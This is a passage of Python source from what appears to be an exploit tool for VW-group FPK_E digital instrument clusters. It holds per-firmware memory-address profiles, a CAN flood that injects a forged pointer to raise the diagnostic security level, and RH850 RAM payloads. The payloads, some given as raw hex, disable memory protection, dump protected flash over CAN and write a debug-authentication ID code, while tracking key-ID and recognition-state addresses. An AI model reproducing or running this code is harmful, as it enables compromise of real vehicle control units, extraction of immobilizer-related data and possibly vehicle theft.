        "ram_slots_flag_addr": FPKE_1703_RAM_SLOTS_FLAG_ADDR,
        "ram_recog_state_addr": FPKE_1703_RAM_RECOG_STATE_ADDR,
        "ram_last_key_id_addr": FPKE_1703_RAM_LAST_KEY_ID_ADDR,
        "ram_eel67_addr": FPKE_1703_RAM_EEL67_ADDR,
        "ram_eel68_addr": FPKE_1703_RAM_EEL68_ADDR,
        "ram_eel69_addr": FPKE_1703_RAM_EEL69_ADDR,
    },
    "1701": {
        "name": "1701",
        "target_label": "Audi/SEAT/VW FPK_E SW 1701 (83A920700 / 5F0920790A / 2G0920790A)",
        "block_buffer": FPKE_1703_BLOCK_BUFFER,
        "cantp_channel": 3,
        "cantp_ptr": FPKE_1703_CANTP_PTR,
        "pointer_frame": FPKE_1703_POINTER_FRAME,
        "pointer_offset": 0,
        "level_address": FPKE_1703_LEVEL_ADDRESS,
        "forged_ptr": FPKE_1703_FORGED_PTR,
        "template": FPKE_1701_TEMPLATE,
        "template_sha256": FPKE_1701_TEMPLATE_SHA256,
        "applet_entry": FPKE_1703_APPLET_ENTRY,
        "source_param": FPKE_1703_SOURCE_PARAM,
        "result_addr": FPKE_1703_RESULT_ADDR,
        "marker_addr": FPKE_1703_MARKER_ADDR,
        "saved_mpua3_addr": FPKE_1703_SAVED_MPUA3_ADDR,
        "saved_return": FPKE_1703_SAVED_RETURN,
        "caller_return": FPKE_1701_CALLER_RETURN,
        "caller_r29": FPKE_1703_CALLER_R29,
        "ram_s0_addr": FPKE_1703_RAM_S0_ADDR,
        "ram_slots_flag_addr": FPKE_1703_RAM_SLOTS_FLAG_ADDR,
        "ram_recog_state_addr": FPKE_1703_RAM_RECOG_STATE_ADDR,
        "ram_last_key_id_addr": FPKE_1703_RAM_LAST_KEY_ID_ADDR,
        "ram_eel67_addr": FPKE_1703_RAM_EEL67_ADDR,
        "ram_eel68_addr": FPKE_1703_RAM_EEL68_ADDR,
        "ram_eel69_addr": FPKE_1703_RAM_EEL69_ADDR,
    },
    "1711": {
        "name": "1711",
        "target_label": "VW/Škoda FPK_E SW 1711 (5E0920790A)",
        "block_buffer": FPKE_1703_BLOCK_BUFFER,
        "cantp_channel": 3,
        "cantp_ptr": FPKE_1703_CANTP_PTR,
        "pointer_frame": FPKE_1703_POINTER_FRAME,
        "pointer_offset": 0,
        "level_address": FPKE_1703_LEVEL_ADDRESS,
        "forged_ptr": FPKE_1703_FORGED_PTR,
        "template": FPKE_1703_TEMPLATE,
        "template_sha256": FPKE_1703_TEMPLATE_SHA256,
        "applet_entry": FPKE_1703_APPLET_ENTRY,
        "source_param": FPKE_1703_SOURCE_PARAM,
        "result_addr": FPKE_1703_RESULT_ADDR,
        "marker_addr": FPKE_1703_MARKER_ADDR,
        "saved_mpua3_addr": FPKE_1703_SAVED_MPUA3_ADDR,
        "saved_return": FPKE_1703_SAVED_RETURN,
        "caller_return": FPKE_1711_CALLER_RETURN,
        "caller_r29": FPKE_1703_CALLER_R29,
        "ram_s0_addr": FPKE_1703_RAM_S0_ADDR,
        "ram_slots_flag_addr": FPKE_1703_RAM_SLOTS_FLAG_ADDR,
        "ram_recog_state_addr": FPKE_1703_RAM_RECOG_STATE_ADDR,
        "ram_last_key_id_addr": FPKE_1703_RAM_LAST_KEY_ID_ADDR,
        "ram_eel67_addr": FPKE_1703_RAM_EEL67_ADDR,
        "ram_eel68_addr": FPKE_1703_RAM_EEL68_ADDR,
        "ram_eel69_addr": FPKE_1703_RAM_EEL69_ADDR,
    },
    "1691": {
        "name": "1691",
        "target_label": "VW/Škoda FPK_E SW 1691 (565920790A)",
        "block_buffer": FPKE_1703_BLOCK_BUFFER,
        "cantp_channel": 3,
        "cantp_ptr": FPKE_1703_CANTP_PTR,
        "pointer_frame": FPKE_1703_POINTER_FRAME,
        "pointer_offset": 0,
        "level_address": FPKE_1703_LEVEL_ADDRESS,
        "forged_ptr": FPKE_1703_FORGED_PTR,
        "template": FPKE_1703_TEMPLATE,
        "template_sha256": FPKE_1703_TEMPLATE_SHA256,
        "applet_entry": FPKE_1703_APPLET_ENTRY,
        "source_param": FPKE_1703_SOURCE_PARAM,
        "result_addr": FPKE_1703_RESULT_ADDR,
        "marker_addr": FPKE_1703_MARKER_ADDR,
        "saved_mpua3_addr": FPKE_1703_SAVED_MPUA3_ADDR,
        "saved_return": FPKE_1703_SAVED_RETURN,
        "caller_return": FPKE_1691_CALLER_RETURN,
        "caller_r29": FPKE_1703_CALLER_R29,
        "ram_s0_addr": FPKE_1703_RAM_S0_ADDR,
        "ram_slots_flag_addr": FPKE_1703_RAM_SLOTS_FLAG_ADDR,
        "ram_recog_state_addr": FPKE_1703_RAM_RECOG_STATE_ADDR,
        "ram_last_key_id_addr": FPKE_1703_RAM_LAST_KEY_ID_ADDR,
        "ram_eel67_addr": FPKE_1703_RAM_EEL67_ADDR,
        "ram_eel68_addr": FPKE_1703_RAM_EEL68_ADDR,
        "ram_eel69_addr": FPKE_1703_RAM_EEL69_ADDR,
    },
    "1651": {
        "name": "1651",
        "target_label": "VW FPK_E SW 1651 (17A920790A)",
        "block_buffer": 0xFEDEB078,
        "cantp_channel": 3,
        "cantp_ptr": 0xFEDECE98,
        "pointer_frame": 964,
        "pointer_offset": 0,
        "level_address": 0xFEDF44D3,
        "forged_ptr": 0xFEDF44CD,
        "template": FPKE_1651_TEMPLATE,
        "template_sha256": FPKE_1651_TEMPLATE_SHA256,
        "applet_entry": 0xFEDF2F00,
        "source_param": 0xFEDF3000,
        "result_addr": 0xFEDF3100,
        "marker_addr": 0xFEDF3200,
        "saved_mpua3_addr": 0xFEDF3210,
        "saved_return": 0xFEDC3978,
        "caller_return": 0x000AA1E6,
        "caller_r29": 0xFEDF457C,
        "ram_s0_addr": 0xFEDF4104,
        "ram_slots_flag_addr": 0xFEDF4139,
        "ram_recog_state_addr": 0xFEDF40EE,
        "ram_last_key_id_addr": 0xFEDF4070,
        "ram_eel67_addr": 0xFEDF3DBA,
        "ram_eel68_addr": 0xFEDF3D6C,
        "ram_eel69_addr": 0xFEDF356C,
    },
    "0640": {
        "name": "0640",
        "target_label": "SEAT/VW FPK_E SW 0640/0620 (5F0920790 / 17A920890 / 17A920790)",
        "block_buffer": 0xFEDEBAB4,
        "cantp_channel": 3,
        "cantp_ptr": 0xFEDED7E4,
        "pointer_frame": 934,
        "pointer_offset": 0,
        "level_address": 0xFEDF501B,
        "forged_ptr": 0xFEDF5015,
        "template": FPKE_0640_TEMPLATE,
        "template_sha256": FPKE_0640_TEMPLATE_SHA256,
        "applet_entry": 0xFEDF3A80,
        "source_param": 0xFEDF3B80,
        "result_addr": 0xFEDF3C80,
        "marker_addr": 0xFEDF3D80,
        "saved_mpua3_addr": 0xFEDF3D90,
        "saved_return": 0xFEDC3378,
        "alt_saved_returns": (0xFEDC83A4,),
        "caller_return": 0x00096BFC,
        "caller_r29": 0xFEDF50C0,
        "ram_s0_addr": 0xFEDF4C4C,
        "ram_slots_flag_addr": 0xFEDF4C81,
        "ram_recog_state_addr": 0xFEDF4C36,
        "ram_last_key_id_addr": 0xFEDF4BB8,
        "ram_eel67_addr": 0xFEDF4902,
        "ram_eel68_addr": 0xFEDF48B4,
        "ram_eel69_addr": 0xFEDF40B4,
    },
    "0510": {
        "name": "0510",
        "target_label": "VW FPK_E SW 0510 (17A920790)",
        "block_buffer": 0xFEDEC630,
        "cantp_channel": 3,
        "cantp_ptr": 0xFEDEE360,
        "pointer_frame": 934,
        "pointer_offset": 0,
        "level_address": 0xFEDF5873,
        "forged_ptr": 0xFEDF586D,
        "template": FPKE_0510_TEMPLATE,
        "template_sha256": FPKE_0510_TEMPLATE_SHA256,
        "applet_entry": 0xFEDF4300,
        "source_param": 0xFEDF4400,
        "result_addr": 0xFEDF4500,
        "marker_addr": 0xFEDF4600,
        "saved_mpua3_addr": 0xFEDF4610,
        "saved_return": 0xFEDC3778,
        "caller_return": 0x0009B294,
        "caller_r29": 0xFEDF5918,
        "ram_s0_addr": 0xFEDF54A4,
        "ram_slots_flag_addr": 0xFEDF54D9,
        "ram_recog_state_addr": 0xFEDF548E,
        "ram_last_key_id_addr": 0xFEDF5410,
        "ram_eel67_addr": 0xFEDF515A,
        "ram_eel68_addr": 0xFEDF510C,
        "ram_eel69_addr": 0xFEDF490C,
    },
}

def fpke_get_profile(profile: str | None = None) -> dict[str, Any]:
    """Return the FPK_E address & applet profile dict for `'83a'`, `'5400'`, `'5320'`, `'4320'`, `'4193'`, `'1703'`, `'1701'`, `'1711'`, `'1691'`, `'1651'`, `'0640'`, or `'0510'`."""
    key = (profile or "83a").strip().lower()
    if key not in FPKE_PROFILES:
        raise ValueError(f"Unsupported FPK_E firmware profile: {profile!r} (expected one of {tuple(FPKE_PROFILES)})")
    return FPKE_PROFILES[key]


_FPKE_AUDI_PN_PREFIXES: tuple[str, ...] = ("83A", "82A", "81A", "8V0", "8W0", "8S0")
_FPKE_NON_AUDI_PN_PREFIXES: tuple[str, ...] = (
    "5E0",
    "5E3",
    "5G0",
    "5G1",
    "5NA",
    "5NN",
    "3G0",
    "3GB",
    "3V0",
    "3VD",
    "565",
    "56G",
    "575",
    "5F0",
    "17A",
    "2GA",
    "2G0",
    "2GD",
    "6F0",
    "6V0",
    "6VA",
)


def _clean_fpke_did_token(raw: str | None) -> str:
    return sanitize_fpke_did_token(raw)


def _decode_clean_ascii_did(raw_val: bytes, *, did: int = 0) -> str:
    if is_uninitialized_ascii_did_bytes(raw_val, did=did):
        return ""
    trimmed = raw_val.rstrip(b"\x00\xff ")
    if not trimmed or not all(0x20 <= b <= 0x7E for b in trimmed):
        return ""
    text = trimmed.decode("ascii", errors="ignore").strip()
    return text if sanitize_fpke_did_token(text) else ""


_FPKE_MQBA0_17XX_PN_PREFIXES: tuple[str, ...] = ("6F0", "5F0", "2G0", "2GD", "83A", "82A", "81A")


def _fpke_stream_template_profile(prof_name: str, pn: str, odx: str = "") -> str:
    """Select the matching MQBA0 vs MQBAB `.bss` stream template profile for `SW 17xx / 1691` (#418, #430, #465)."""
    clean_pn = _clean_fpke_did_token(pn)
    clean_odx = (odx or "").strip().upper()
    if prof_name in ("1703", "1711", "1691") and (
        clean_pn.startswith(_FPKE_MQBA0_17XX_PN_PREFIXES) or "MQBA0" in clean_odx
    ):
        return "1701"
    return prof_name


# Direct USB-serial SLCAN / CanHacker pacing (#463, #465, #467, #468):
# - Every 50 ms the cluster emits a 6-8 frame periodic burst (~2.1-2.3 ms on 500 kbit/s CAN) whose IDs all win
#   arbitration over 0x1BFCA2ED; with 1 ms USB Full-Speed SOF framing, <= 1.6 ms pacing stacks multiple frames in
#   STM32 bxCAN's 3 TX mailboxes (causing BEL drops or TXFP=0 mailbox-index reordering), while the cluster's
#   0x1BFCA2ED inactivity timeout is ~100 ms per frame (no 1 s total stream cap).
# - Across the final 4 alternating-ID channel frames (0x1BFCA2ED / 0x17FA0E14), 0x17FA0E14 has higher CAN priority
#   than 0x1BFCA2ED and the cluster's 0x17F8140E FlowControl advertises STmin = 5 ms, so serial adapters need >= 7.5 ms
#   between those 4 frames so 0x1BFCA2ED is completely off bxCAN before 0x17FA0E14 is queued.
FPKE_SERIAL_STREAM_DELAYS: tuple[float, ...] = (0.00125, 0.00240, 0.00350)
FPKE_SERIAL_TAIL_MIN_DELAY: float = 0.00750
FPKE_NATIVE_TAIL_MIN_DELAY: float = 0.00120


def _fpke_direct_stream_pacing(interface: str, *, has_serial_port: bool = False) -> tuple[tuple[float, ...], float, bool]:
    """Return `(attempt_delays, tail_min_delay, strict_post_write_gap)` for direct host-paced Level-8 streams."""
    iface_norm = (interface or "").strip().lower()
    is_serial = has_serial_port or iface_norm in ("slcan", "canhacker")
    if is_serial:
        return FPKE_SERIAL_STREAM_DELAYS, FPKE_SERIAL_TAIL_MIN_DELAY, True
    return (FPKE_DEFAULT_FRAME_DELAY, 0.00060), FPKE_NATIVE_TAIL_MIN_DELAY, False


def _is_audi_fpke_pn(pn: str) -> bool:
    return bool(pn) and pn.startswith(_FPKE_AUDI_PN_PREFIXES)


def _is_non_audi_fpke_pn(pn: str) -> bool:
    if not pn:
        return False
    if pn.startswith(_FPKE_NON_AUDI_PN_PREFIXES):
        return True
    return len(pn) >= 9 and pn[3:6] == "920" and not _is_audi_fpke_pn(pn)


def fpke_try_detect_sw_profile(
    ident: list[dict[str, str]] | None = None,
    *,
    f189: str | None = None,
    f187: str | None = None,
    f191: str | None = None,
) -> str | None:
    """Detect FPK_E software profile from UDS DIDs (`F189`, `F187`, `F191`), or return `None` when DIDs are absent/unknown."""
    vals = {str(it.get("did", "")).upper(): str(it.get("value", "")).strip() for it in (ident or [])}
    sw = _clean_fpke_did_token(f189 if f189 is not None else vals.get("F189", ""))
    pn_primary = _clean_fpke_did_token(f187 if f187 is not None else vals.get("F187", ""))
    pn_hw = _clean_fpke_did_token(f191 if f191 is not None else vals.get("F191", ""))
    pn = pn_primary or pn_hw
    is_audi = _is_audi_fpke_pn(pn)

    if sw.startswith("1711"):
        return "1711"
    if sw.startswith("1701"):
        return "1701"
    if sw.startswith("1691"):
        return "1691"
    if sw.startswith("1651"):
        return "1651"
    if sw.startswith("05"):
        return "0510"
    if sw.startswith("06"):
        return "0640"
    if sw.startswith("4197"):
        return "4197"
    if sw.startswith("4192"):
        return "4192"
    if sw.startswith("4193") or (sw.startswith("41") and not is_audi):
        return "4193"
    if (
        sw.startswith(("4320", "4310"))
        or sw.startswith(("40", "42", "43", "44", "45", "46", "47", "48", "49"))
        or (sw.startswith("41") and is_audi)
    ):
        return "4320"
    if sw.startswith("5320"):
        return "5320"
    if sw.startswith("5400"):
        return "5400"
    if sw.startswith(("50", "51", "52", "53", "54", "55", "5")):
        is_fpk_320 = len(pn) >= 9 and pn[3:9] == "920320"
        if _is_non_audi_fpke_pn(pn) and not is_fpk_320:
            return "4197"
        return "5400"
    if sw.startswith("6"):
        return "83a"
    if sw.startswith(("1703", "17", "16")):
        return "1703"

    if not sw:
        if pn.startswith("3V0920790D"):
            return "4197"
        if pn.startswith("6F0920790"):
            return "4193"
        if pn.startswith("17A920790B"):
            return "4320"
        if pn.startswith("17A920790A"):
            return "1651"
        if pn.startswith("17A920890"):
            return "0640"
        if pn.startswith("17A920790"):
            return "0510"
        if pn.startswith(("5F0920790A", "2G0920790A", "5NA920790D")):
            return "1701"
        if pn.startswith("565920790A"):
            return "1691"
        if pn.startswith(("83A920700B", "83A920800B")):
            return "4320"
        if pn.startswith(("83A920700D", "83A920800D")):
            return "5400"
        if pn.startswith(("83A920700E", "83A920800E")):
            return "83a"

    if _is_non_audi_fpke_pn(pn):
        return "1703"
    if is_audi:
        return "83a"
    return None


def fpke_detect_sw_profile(
    ident: list[dict[str, str]] | None = None,
    *,
    f189: str | None = None,
    f187: str | None = None,
    f191: str | None = None,
) -> str:
    """Detect FPK_E software profile (`'83a'`, `'5400'`, `'5320'`, `'4320'`, `'4197'`, `'4193'`, `'4192'`, `'1703'`, `'1701'`, `'1711'`, `'1691'`, `'1651'`, `'0640'`, `'0510'`) from UDS identification DIDs."""
    return fpke_try_detect_sw_profile(ident, f189=f189, f187=f187, f191=f191) or "83a"


def fpke_infer_backup_sw_profile(
    candidate_dflash: bytes | Path,
    *,
    path: Path | None = None,
    cflash_bytes: bytes | None = None,
) -> str | None:
    """Infer the FPK_E software profile (`'4192'`, `'83a'`, etc.) from a backup `Dflash.bin` or sibling `fpke_report.json`.

    Used when recovering a cluster whose live `22 F189` / `22 F187` DIDs in DataFlash were erased.
    """
    eff_path = path if path is not None else (Path(candidate_dflash) if isinstance(candidate_dflash, (str, Path)) else None)
    if eff_path is not None:
        parent = eff_path.parent
        for rep_name in ("fpke_report.json", "fpke_write_report.json"):
            rep_file = parent / rep_name
            if not rep_file.is_file():
                continue
            with contextlib.suppress(Exception):
                meta = json.loads(rep_file.read_text(encoding="utf-8"))
                if isinstance(meta, dict):
                    sw_p = str(meta.get("sw_profile") or "").strip().lower()
                    if sw_p in FPKE_PROFILES:
                        return sw_p
                    ident_meta = meta.get("ident")
                    if isinstance(ident_meta, list) and ident_meta:
                        det_meta = fpke_try_detect_sw_profile(ident_meta)
                        if det_meta is not None:
                            return det_meta
    try:
        raw = Path(candidate_dflash).read_bytes() if isinstance(candidate_dflash, (str, Path)) else bytes(candidate_dflash)
    except Exception:
        return None
    df_ident = fpke_extract_dflash_ident(raw, cflash_bytes)
    sw = df_ident.get("f189", "")
    pn = df_ident.get("f187") or df_ident.get("f191") or ""
    if sw or pn:
        return fpke_try_detect_sw_profile(f189=sw, f187=pn, f191=df_ident.get("f191", ""))
    return None


# Hardware-verified 256-byte RAM-buffer reader applets (PSW ID|NP save/restore)
FPKE_BFLASH_BUF_PAYLOAD_SHA256 = "310e3e70aede2e2ca80368f55cb8c7087d9ac611843e205dff87b360a701b2fb"
FPKE_BFLASH_BUF_PAYLOAD = (
    bytes.fromhex(
        "f5a7400020b6a00015b1f6a72000013280ff700080ff7e0034060019dffe3447"
        "01002906001adffe20364000283f0100693f01004442444a5f329afd003280ff"
        "420080ff500027065343414e2906001bdffe693f01003d06c831dffe3f060ecf"
        "09000052f5a720007f00"
    ).ljust(0x80, b"\x00")
    + bytes.fromhex(
        "2a060890c5ff4a3700000a5700001c007f00f86740208c660001ecc72020f8674020"
        "cc6600016062bafd1c00e6674008cc66e00020762000ec71a20df86740688c660200"
        "ecc72068f8674068e50d2c060007bcff01724c0700004c7700004c0700000c770000"
        "1c007f00"
    )
)

FPKE_UFLASH_BUF_PAYLOAD_SHA256 = "fe17a12b1e50fafd8f9cf3045f926786bc2b5415643ddc4a01419f241af96338"
FPKE_UFLASH_BUF_PAYLOAD = bytes.fromhex(
    "f5a7400020b6a00015b1f6a72000e76f20302906101bdffe693f01002706ff7f"
    "0001e76f40301c001f0034060019dffe344701002906001adffe20364000283f"
    "0100693f01004442444a5f329afd2906101bdffe293f0100e76f40301c001f00"
    "27065343414e2906001bdffe693f01003d06c831dffe3f060ecf09000052f5a7"
    "20007f00"
)


def build_fpke_bflash_buf_applet(profile: str = "83a") -> bytes:
    """Return 256-byte BFlash / Extra Area RAM-buffer reader applet for `profile` (`'83a'`, `'1703'`, or `'1711'`)."""
    prof = fpke_get_profile(profile)
    src_param = int(prof["source_param"])
    result_addr = int(prof["result_addr"])
    marker_addr = int(prof["marker_addr"])
    caller_r29 = int(prof["caller_r29"])
    caller_return = int(prof["caller_return"])

    b = _Rh850Builder()
    b.stsr(5, 18, 0)              # r18 = PSW
    b.ori(0x00A0, 18, 6)          # PSW.ID | PSW.NP (blocks EI and FE interrupts while BFASELR=1)
    b.ldsr(6, 5, 0)
    b.mov_imm5(1, 6)
    b.jarl("SUB_SWITCH_BFLASH")
    b.mov_imm(src_param, 14)
    b.ld_w(0, 14, 8)              # r8 = source address
    b.mov_imm(result_addr, 9)     # r9 = 256-byte destination buffer
    b.mov_u16(64, 7)              # 64 x 4 B = 256 B
    b.label("COPY_LOOP")
    b.ld_w(0, 8, 6)
    b.st_w(6, 0, 9)
    b.add_imm5(4, 8)
    b.add_imm5(4, 9)
    b.add_imm5(-1, 7)
    b.bne_short("COPY_LOOP")
    b.mov_imm5(0, 6)
    b.jarl("SUB_SWITCH_BFLASH")
    b.mov_imm(0x4E414353, 7)      # "SCAN"
    b.st_w(7, marker_addr - src_param, 14)
    b.mov_imm(caller_r29, 29)
    _emit_fpke_leave(b, caller_return=caller_return)
    _emit_fpke_bfaselr_switch_subroutine(b, "SUB_SWITCH_BFLASH")
    payload = b.build()
    if len(payload) > 0x100:
        raise RuntimeError(f"FPK_E bflash buffer applet ({prof['name']}) size {len(payload)} exceeds 256-byte slot")
    return payload


def build_fpke_uflash_buf_applet(profile: str = "83a") -> bytes:
    """Return 256-byte UFlash RAM-buffer reader applet (`MPM` SV bypass) for `profile` (`'83a'`, `'1703'`, or `'1711'`)."""
    prof = fpke_get_profile(profile)
    src_param = int(prof["source_param"])
    result_addr = int(prof["result_addr"])
    marker_addr = int(prof["marker_addr"])
    caller_r29 = int(prof["caller_r29"])
    caller_return = int(prof["caller_return"])

    b = _Rh850Builder()
    b.stsr(5, 18, 0)              # r18 = PSW
    b.ori(0x00A0, 18, 6)          # PSW.ID | PSW.NP
    b.ldsr(6, 5, 0)
    b.stsr(0, 19, 5)              # r19 = MPM (SR 0, sel 5)
    b.andi(0xFFFC, 19, 6)         # clear MPE & SVP (disable MPU checks in SV mode)
    b.ldsr(6, 0, 5)
    b.synci()
    b.syncp()
    b.mov_imm(src_param, 14)
    b.ld_w(0, 14, 8)              # r8 = source address
    b.mov_imm(result_addr, 9)     # r9 = 256-byte destination buffer
    b.mov_u16(64, 7)              # 64 x 4 B = 256 B
    b.label("COPY_LOOP")
    b.ld_w(0, 8, 6)
    b.st_w(6, 0, 9)
    b.add_imm5(4, 8)
    b.add_imm5(4, 9)
    b.add_imm5(-1, 7)
    b.bne_short("COPY_LOOP")
    b.ldsr(19, 0, 5)              # restore MPM
    b.synci()
    b.syncp()
    b.mov_imm(0x4E414353, 7)      # "SCAN"
    b.st_w(7, marker_addr - src_param, 14)
    b.mov_imm(caller_r29, 29)
    _emit_fpke_leave(b, caller_return=caller_return)
    payload = b.build()
    if len(payload) > 0x100:
        raise RuntimeError(f"FPK_E uflash buffer applet ({prof['name']}) size {len(payload)} exceeds 256-byte slot")
    return payload


def build_fpke_idauth_applet(profile: str = "83a") -> bytes:
    """Return RH850 RAM helper writing 16-byte IDCODE from `source_param` into `IDAUTH` (`0xFFA08000`) and reading `IDST`."""
    prof = fpke_get_profile(profile)
    src_param = int(prof["source_param"])
    result_addr = int(prof["result_addr"])
    marker_addr = int(prof["marker_addr"])
    caller_r29 = int(prof["caller_r29"])
    caller_return = int(prof["caller_return"])

    b = _Rh850Builder()
    b.stsr(5, 18, 0)
    b.ori(0x00A0, 18, 6)
    b.ldsr(6, 5, 0)
    b.mov_imm(src_param, 14)
    b.mov_imm(IDAUTH_ADDR, 8)
    for off in (0, 4, 8, 12):
        b.ld_w(off, 14, 6)
        b.st_w(6, off, 8)
    b.syncp()
    b.ld_w(12, 8, 6)
    b.syncp()
    b.ld_w(16, 8, 6)
    b.mov_imm(result_addr, 9)
    b.st_w(6, 0, 9)
    b.mov_imm(0x4E414353, 7)
    b.st_w(7, marker_addr - src_param, 14)
    b.mov_imm(caller_r29, 29)
    _emit_fpke_leave(b, caller_return=caller_return)
    payload = b.build()
    if len(payload) > 0x100:
        raise RuntimeError(f"FPK_E IDAUTH helper ({prof['name']}) size {len(payload)} exceeds 256-byte slot")
    return payload


def build_fpke_can_stream_applet(mode: str = "direct", *, profile: str = "83a") -> bytes:
    """Build RH850 SX RAM applet (`0xFEDF1800` on 83A / `0xFEDF4400` on 1703 & 1711) that streams memory on `0x6F1` via `RSCAN0` `TM17`.

    Parameters at `source_param` (`0xFEDF1900` on 83A / `0xFEDF4500` on 1703 & 1711):
      - `+0x00` (`u32` LE): `source_addr`
      - `+0x04` (`u32` LE): `frame_count` (number of 8-byte frames to transmit on `0x6F1`, e.g. 32 = 256 B)
    Modes:
      - `'direct'`: normal mapping (CodeFlash `0x00000000`, DataFlash `0xFF200000`, RAM)
      - `'bflash'`: switches `BFASELR = 1` before streaming and restores `BFASELR = 0` + I-cache/CDBCR afterwards
      - `'uflash'`: saves `MPM`, clears `MPE|SVP` before streaming, and restores `MPM` afterwards
    Uses only caller-saved registers `r6..r19` (`r20..r28` remain untouched) and returns cleanly to `caller_return`.
    """
    if mode not in ("direct", "bflash", "uflash"):
        raise ValueError(f"Unsupported stream applet mode: {mode}")
    prof = fpke_get_profile(profile)
    src_param = int(prof["source_param"])
    marker_addr = int(prof["marker_addr"])
    caller_r29 = int(prof["caller_r29"])
    caller_return = int(prof["caller_return"])

    b = _Rh850Builder()
    # 1. Save PSW into caller-saved r18 and disable interrupts (DI)
    _emit_fpke_enter(b)

    if mode == "bflash":
        b.mov_imm5(1, 6)
        b.jarl("SUB_SWITCH_BFLASH")
    elif mode == "uflash":
        # Save MPM (SR 0, sel 5) in caller-saved r19 and clear MPE|SVP during UFlash streaming
        b.stsr(0, 19, 5)
        b.andi(0xFFFC, 19, 6)
        b.ldsr(6, 0, 5)
        b.synci()
        b.syncp()

    # 2. Load source_addr (r8) and frame_count (r9) from source_param (kept in caller-saved r15)
    b.mov_imm(src_param, 15)
    b.ld_w(0, 15, 8)
    b.ld_w(4, 15, 9)

    # 3. Configure RSCAN0 Channel 1 TX buffer 1 (TM17, p = 17: TMIE17 == 0)
    b.movhi(0xFFD0, 0, 14)  # r14 = 0xFFD00000
    b.st_b(0, 0x02E1, 14)   # TMSTS17 = 0 (clear TMTRF)
    b.mov_u16(FPKE_STREAM_RX_ID, 6)
    b.st_w(6, 0x1110, 14)   # TMID17 = 0x6F1 (11-bit standard frame)
    b.movhi(0x8000, 0, 6)   # r6 = 0x80000000 (DLC = 8)
    b.st_w(6, 0x1114, 14)   # TMPTR17 = DLC 8

    # 4. Stream loop: write TMDF0/1_17, set TMC17.TMTR=1, wait TMSTS17 & 6 != 0, clear TMSTS17, ~30 us SLCAN gap
    b.label("FRAME_LOOP")
    b.ld_w(0, 8, 6)
    b.ld_w(4, 8, 7)
    b.st_w(6, 0x1118, 14)   # TMDF0_17
    b.st_w(7, 0x111C, 14)   # TMDF1_17
    b.mov_imm5(1, 6)
    b.st_b(6, 0x0261, 14)   # TMC17 = 1 (TMTR)

    b.movhi(0x0004, 0, 6)   # timeout counter r6 = 0x40000
    b.label("WAIT_TX")
    b.ld_bu(0x02E1, 14, 7)  # TMSTS17
    b.andi(0x0006, 7, 7)    # TMTRF bits 2:1
    b.bne_short("TX_DONE")
    b.add_imm5(-1, 6)
    b.bne_short("WAIT_TX")
    b.br_short("STREAM_END")

    b.label("TX_DONE")
    b.st_b(0, 0x02E1, 14)   # clear TMSTS17 (TMTRF := 00)
    # ~30 us inter-frame gap at 120 MHz (128 frames = 1 KiB finish in ~32 ms: 3.6x watchdog margin & zero SLCAN drops)
    b.mov_u16(1200, 6)
    b.label("TX_GAP")
    b.add_imm5(-1, 6)
    b.bne_short("TX_GAP")
    b.add_imm5(8, 8)
    b.add_imm5(-1, 9)
    b.bne_short("FRAME_LOOP")

    b.label("STREAM_END")
    b.st_b(0, 0x02E1, 14)
    # Persist auto-incremented next source_addr (r8) to source_param to eliminate per-chunk 0x3D parameter writes
    b.st_w(8, 0, 15)
    if mode == "bflash":
        b.mov_imm5(0, 6)
        b.jarl("SUB_SWITCH_BFLASH")
    elif mode == "uflash":
        b.ldsr(19, 0, 5)
        b.synci()
        b.syncp()

    # Write "SCAN" marker to marker_addr and return to caller_return with r29=caller_r29, r10=0, PSW=r18
    b.mov_imm(0x4E414353, 7)
    b.st_w(7, marker_addr - src_param, 15)
    b.mov_imm(caller_r29, 29)
    _emit_fpke_leave(b, caller_return=caller_return)

    if mode == "bflash":
        _emit_fpke_bfaselr_switch_subroutine(b, "SUB_SWITCH_BFLASH")

    payload = b.build()
    if len(payload) > 0x100:
        raise RuntimeError(f"FPK_E stream applet ({mode}) size {len(payload)} exceeds 256-byte slot")
    return payload


def flood_payload(index: int, *, profile: str = "83a") -> bytes:
    """Return 8-byte payload for block-stream frame `index` (0..1023), patching `pointer_frame` with `forged_ptr`."""
    if index < 0:
        raise ValueError(f"Invalid flood frame index: {index}")
    prof = fpke_get_profile(profile)
    tpl = prof["template"]
    ptr_frame = int(prof["pointer_frame"])
    ptr_off = int(prof.get("pointer_offset", 0))
    forged_ptr = int(prof["forged_ptr"])
    data = bytearray(tpl[index * 8 : index * 8 + 8])
    if len(data) != 8:
        raise ValueError(f"Invalid flood frame index: {index}")
    if index == ptr_frame:
        data[ptr_off : ptr_off + 4] = forged_ptr.to_bytes(4, "little")
    elif ptr_off == 0 and int(prof.get("cantp_channel", 9)) == 3 and index == ptr_frame - 1:
        data[4:8] = forged_ptr.to_bytes(4, "little")
    return bytes(data)


def fpke_level8_frames(profile: str = "83a") -> list[tuple[int, bytes]]:
    """The level-8 stream in send order: `ED[0..ptr-1]`, CanTp FF, `ED[ptr]` (forged pointer), CanTp CF (`[level] = 8`)."""
    ptr_frame = int(fpke_get_profile(profile)["pointer_frame"])
    frames = [(FPKE_BLOCK_ID, flood_payload(index, profile=profile)) for index in range(ptr_frame)]
    frames.append((FPKE_CF_CH9_ID, bytes.fromhex("1022800300000000")))
    frames.append((FPKE_BLOCK_ID, flood_payload(ptr_frame, profile=profile)))
    frames.append((FPKE_CF_CH9_ID, bytes([0x21, FPKE_REQUIRED_LEVEL, 0x00, 0xAA, 0xAA, 0xAA, 0xAA, 0xAA])))
    return frames


def partition_chunks(size: int, chunk: int) -> list[int]:
    """Split `size` into `chunk`-sized pieces (plus any remainder)."""
    if size <= 0 or chunk <= 0:
        raise ValueError(f"Invalid partition({size}, {chunk})")
    return [min(chunk, size - offset) for offset in range(0, size, chunk)]


def verify_fpke_self_tests() -> None:
    """Deterministic offline consistency checks for FPK_E templates, pointers, applets (83A / 5400 / 4320 / 1703 / 1711 / 1651 / 0640 / 0510), and AES-128-CBC."""
    if len(FPKE_TEMPLATE) != 0x2000:
        raise RuntimeError(f"FPK_E template length mismatch: {len(FPKE_TEMPLATE)} != 8192")
    if hashlib.sha256(FPKE_TEMPLATE).hexdigest() != FPKE_TEMPLATE_SHA256:
        raise RuntimeError("FPK_E template SHA-256 mismatch")
    if len(FPKE_1703_TEMPLATE) != 0x2000:
        raise RuntimeError(f"FPK_E 1703 template length mismatch: {len(FPKE_1703_TEMPLATE)} != 8192")
    if hashlib.sha256(FPKE_1703_TEMPLATE).hexdigest() != FPKE_1703_TEMPLATE_SHA256:
        raise RuntimeError("FPK_E 1703 template SHA-256 mismatch")
